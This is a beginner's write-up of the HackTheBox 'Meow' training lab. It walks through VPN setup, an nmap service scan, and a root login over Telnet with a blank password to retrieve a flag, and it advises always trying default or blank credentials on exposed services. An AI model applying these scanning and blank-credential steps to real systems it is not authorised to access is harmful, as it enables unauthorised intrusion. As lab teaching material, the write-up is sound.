# HackTheBox — Meow Writeup
**Difficulty:** Very Easy  
**OS:** Linux  
**Category:** Starting Point — Tier 0  
**Date:** June 24, 2026

---

## Summary

Meow is the first Starting Point machine on HackTheBox. It teaches the basics of VPN setup, port scanning with Nmap, and connecting to a misconfigured Telnet service that allows root login with no password.

---

## Reconnaissance

First, connected to the HTB Starting Point VPN:

```bash
sudo openvpn machines_eu-5.ovpn
```

Waited for `Initialization Sequence Completed`, then verified connectivity:

```bash
ping 10.129.122.163
```

Then ran an Nmap scan to discover open ports:

```bash
nmap -Pn -sV 10.129.122.163
```

**Result:**
```
PORT   STATE SERVICE VERSION
23/tcp open  telnet
```

Port 23 is **Telnet** — an old, unencrypted remote login protocol.

---

## Exploitation

Connected via Telnet:

```bash
telnet 10.129.122.163
```

When prompted for login, tried `root` with a blank password:

```
Meow login: root
Password: [blank — just pressed Enter]
```

Got in as root immediately — the service had no password protection.

---

## Flag

```bash
ls
cat flag.txt
```

Flag retrieved. Machine pwned. ✅

---

## What I Learned

- How HTB VPN works and the difference between Starting Point and Machines VPN
- Using `nmap -Pn -sV` to scan for open ports and services
- Telnet is insecure and should never be exposed without authentication
- Always try default/blank credentials on exposed services

---

*First machine. Many more to come. 🔒*
